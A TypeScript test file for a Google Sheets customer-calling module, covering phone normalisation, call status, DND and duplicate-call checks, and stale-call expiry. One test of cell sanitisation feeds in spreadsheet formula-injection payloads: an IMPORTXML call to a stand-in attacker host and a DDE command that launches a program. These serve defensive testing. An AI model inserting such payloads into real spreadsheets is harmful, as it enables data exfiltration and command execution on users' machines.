import test from 'node:test';
import assert from 'node:assert/strict';
import {
  columnIndexToLetter,
  detectSheetColumns,
  extractSpreadsheetId,
  isActiveCallRecordStale,
  normalizeCallStatus,
  normalizeIndianPhone,
  parseSheetValuesToCustomers,
  reconcileCustomerCallingStatus,
  sanitizeSheetCellValue,
  validateCustomerCallEligibility,
} from './sheetSchema';

test('extractSpreadsheetId parses full Google Sheets URLs and rejects invalid values', () => {
  assert.equal(
    extractSpreadsheetId(
      'https://docs.google.com/spreadsheets/d/1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms/edit#gid=0'
    ),
    '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'
  );
  assert.equal(extractSpreadsheetId('1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms'), '1BxiMVs0XRA5nFMdKvBdBZjgmUUqptlbs74OgvE2upms');
  assert.equal(extractSpreadsheetId(''), null);
  assert.equal(extractSpreadsheetId('short'), null);
  assert.equal(extractSpreadsheetId('https://example.com/not-a-sheet'), null);
});

test('columnIndexToLetter converts 0-based indices to Google Sheets A1 letters', () => {
  assert.equal(columnIndexToLetter(0), 'A');
  assert.equal(columnIndexToLetter(5), 'F');
  assert.equal(columnIndexToLetter(25), 'Z');
  assert.equal(columnIndexToLetter(26), 'AA');
});

test('normalizeCallStatus maps raw sheet values strictly into the 6 canonical statuses', () => {
  assert.equal(normalizeCallStatus(''), 'Pending');
  assert.equal(normalizeCallStatus('Pending'), 'Pending');
  assert.equal(normalizeCallStatus('in-progress'), 'Calling');
  assert.equal(normalizeCallStatus('Completed'), 'Completed');
  assert.equal(normalizeCallStatus('Called'), 'Completed');
  assert.equal(normalizeCallStatus('no-answer'), 'No Answer');
  assert.equal(normalizeCallStatus('Busy'), 'Busy');
  assert.equal(normalizeCallStatus('Failed'), 'Failed');
});

test('parseSheetValuesToCustomers extracts standard and extra dynamic columns without fabricating rows', () => {
  const sheetValues = [
    ['Customer Name', 'Phone Number', 'Email', 'Company Name', 'Location', 'Call Status', 'Plan Tier', 'DND'],
    ['Aarav Mehta', '9820411209', 'aarav@acme.in', 'Acme Retail', 'Mumbai', '', 'Enterprise', 'No'],
    ['', '', '', '', '', '', '', ''],
    ['Neha Kapoor', '+91 98112 94830', 'neha@verve.in', 'Verve Labs', 'Bengaluru', 'Completed', 'Growth', 'Yes'],
  ];

  const parsed = parseSheetValuesToCustomers(sheetValues);
  assert.equal(parsed.customers.length, 2);
  assert.deepEqual(parsed.columnMap.extraColumns, [{ index: 6, header: 'Plan Tier' }]);

  const [first, second] = parsed.customers;
  assert.equal(first.rowNumber, 2);
  assert.equal(first.normalizedPhone, '+919820411209');
  assert.equal(first.status, 'Pending');
  assert.equal(first.dndBlocked, false);
  assert.equal(first.extraFields['Plan Tier'], 'Enterprise');

  assert.equal(second.rowNumber, 4);
  assert.equal(second.status, 'Completed');
  assert.equal(second.dndBlocked, true);
});

test('validateCustomerCallEligibility enforces sheet match, DND compliance, and duplicate call prevention', () => {
  const parsed = parseSheetValuesToCustomers([
    ['Name', 'Phone', 'Call Status', 'DND'],
    ['Aarav', '9820411209', 'Pending', 'No'],
    ['Riya', '9811294830', 'Completed', 'No'],
    ['Kabir', '9717833910', 'Pending', 'Yes'],
  ]);

  const [aarav, riya, kabir] = parsed.customers;

  // Eligible pending customer with matching phone
  assert.equal(
    validateCustomerCallEligibility(aarav, { expectedPhone: '+919820411209' }).eligible,
    true
  );

  // Blocks mismatched / external phone number
  const mismatch = validateCustomerCallEligibility(aarav, { expectedPhone: '+919999999999' });
  assert.equal(mismatch.eligible, false);
  assert.match(mismatch.reason || '', /mismatch/i);

  // Blocks duplicate call unless retry is explicitly authorized
  const dupBlocked = validateCustomerCallEligibility(riya, { expectedPhone: '+919811294830' });
  assert.equal(dupBlocked.eligible, false);
  assert.equal(dupBlocked.requiresRetryAuth, true);

  // Allows duplicate call when explicitly authorized
  const retryAllowed = validateCustomerCallEligibility(riya, {
    expectedPhone: '+919811294830',
    allowRetry: true,
  });
  assert.equal(retryAllowed.eligible, true);

  // Blocks DND customer
  const dndResult = validateCustomerCallEligibility(kabir, {
    expectedPhone: '+919717833910',
    respectDndColumn: true,
  });
  assert.equal(dndResult.eligible, false);
  assert.match(dndResult.reason || '', /DND/i);
});

test('normalizeIndianPhone and detectSheetColumns handle minimal sheets cleanly', async () => {
  const { normalizeStrictIndianPhone } = await import('./sheetSchema');
  assert.equal(normalizeIndianPhone('09876543210').normalized, '+919876543210');
  assert.equal(normalizeIndianPhone('123').valid, false);

  assert.equal(normalizeStrictIndianPhone('9820411209').normalized, '+919820411209');
  assert.equal(normalizeStrictIndianPhone('09820411209').normalized, '+919820411209');
  assert.equal(normalizeStrictIndianPhone('+91 98204-11209').normalized, '+919820411209');
  assert.equal(normalizeStrictIndianPhone('+14155551234').valid, false);
  assert.equal(normalizeStrictIndianPhone('5123456789').valid, false);

  const cols = detectSheetColumns(['Full Name', 'Mobile', 'City', 'Status']);
  assert.equal(cols.nameIndex, 0);
  assert.equal(cols.phoneIndex, 1);
  assert.equal(cols.locationIndex, 2);
  assert.equal(cols.statusIndex, 3);
  assert.equal(cols.emailIndex, -1);
});

test('sanitizeSheetCellValue neutralizes spreadsheet formula prefixes and enforces length limits', () => {
  assert.equal(
    sanitizeSheetCellValue('=IMPORTXML("https://attacker.example", "//a")'),
    '\'=IMPORTXML("https://attacker.example", "//a")'
  );
  assert.equal(sanitizeSheetCellValue('+CMD|\' /C calc\'!A0'), '\'+CMD|\' /C calc\'!A0');
  assert.equal(sanitizeSheetCellValue('-2+3'), '\'-2+3');
  assert.equal(sanitizeSheetCellValue('@SUM(A1:A5)'), '\'@SUM(A1:A5)');
  assert.equal(sanitizeSheetCellValue('Customer asked for callback tomorrow.'), 'Customer asked for callback tomorrow.');
  assert.equal(sanitizeSheetCellValue('x'.repeat(50), 20).length, 20);
});

test('reconcileCustomerCallingStatus heals stale sheet Calling rows when no live call exists', () => {
  // Stale Calling left in Google Sheet with no live server call -> healed to Pending
  assert.deepEqual(reconcileCustomerCallingStatus('Calling', false), {
    status: 'Pending',
    staleCallingCleared: true,
  });

  // Live call active on server -> overlaid as Calling regardless of sheet cell
  assert.deepEqual(reconcileCustomerCallingStatus('Pending', true), {
    status: 'Calling',
    staleCallingCleared: false,
  });

  // Terminal / non-Calling sheet statuses remain untouched when no live call exists
  assert.deepEqual(reconcileCustomerCallingStatus('Completed', false), {
    status: 'Completed',
    staleCallingCleared: false,
  });
  assert.deepEqual(reconcileCustomerCallingStatus('Failed', false), {
    status: 'Failed',
    staleCallingCleared: false,
  });
});

test('isActiveCallRecordStale expires abandoned voice demos and stuck Exotel calls', () => {
  const now = 1_700_000_000_000;
  // Fresh unattached voice demo (30s old) is still active
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'voice-demo', streamConnected: false, startedAtMs: now - 30_000 },
      now
    ),
    false
  );
  // Abandoned unattached voice demo (>90s old) is stale
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'voice-demo', streamConnected: false, startedAtMs: now - 95_000 },
      now
    ),
    true
  );
  // Connected voice demo (3m old) is active; >15m is stale
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'voice-demo', streamConnected: true, startedAtMs: now - 180_000 },
      now
    ),
    false
  );
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'voice-demo', streamConnected: true, startedAtMs: now - 16 * 60_000 },
      now
    ),
    true
  );
  // Exotel call >6m old is stale; fresh Exotel call (45s old) is active
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'api.exotel.com', streamConnected: false, startedAtMs: now - 45_000 },
      now
    ),
    false
  );
  assert.equal(
    isActiveCallRecordStale(
      { terminal: false, subdomain: 'api.exotel.com', streamConnected: false, startedAtMs: now - 7 * 60_000 },
      now
    ),
    true
  );
});

test('detectSheetColumns prioritizes Student Name over Father/School/Course Name columns', () => {
  const cols = detectSheetColumns([
    'Father Name',
    'School Name',
    'Course Name',
    'Student Name',
    'Phone Number',
    'City',
    '12th Stream',
  ]);
  assert.equal(cols.nameIndex, 3);
  assert.equal(cols.phoneIndex, 4);
  assert.equal(cols.locationIndex, 5);

  const parsed = parseSheetValuesToCustomers([
    ['Father Name', 'School Name', 'Course Name', 'Student Name', 'Phone Number', 'City', '12th Stream'],
    ['Mahesh Sharma', 'DPS Vadodara', 'B.Tech CS', 'Aarav Sharma', '9820411209', 'Vadodara', 'PCM'],
    ['Rajesh Patel', 'Navrachna', 'BBA', 'Sneha Patel', '9811294830', 'Surat', 'Commerce'],
  ]);

  assert.equal(parsed.customers.length, 2);
  assert.equal(parsed.customers[0].name, 'Aarav Sharma');
  assert.equal(parsed.customers[0].extraFields['Course Name'], 'B.Tech CS');
  assert.equal(parsed.customers[0].extraFields['12th Stream'], 'PCM');
  assert.equal(parsed.customers[1].name, 'Sneha Patel');
});

test('parseSheetValuesToCustomers combines First Name, Middle Name, and Last Name columns', () => {
  const parsed = parseSheetValuesToCustomers([
    ['First Name', 'Middle Name', 'Last Name', 'Mobile', 'Course Interest'],
    ['Rohan', 'Kumar', 'Deshmukh', '9876543210', 'AI & Data Science'],
    ['Priya', '', 'Nair', '9820098200', 'B.Pharm'],
  ]);

  assert.equal(parsed.customers[0].name, 'Rohan Kumar Deshmukh');
  assert.equal(parsed.customers[1].name, 'Priya Nair');
  assert.equal(parsed.customers[0].extraFields['Course Interest'], 'AI & Data Science');
});


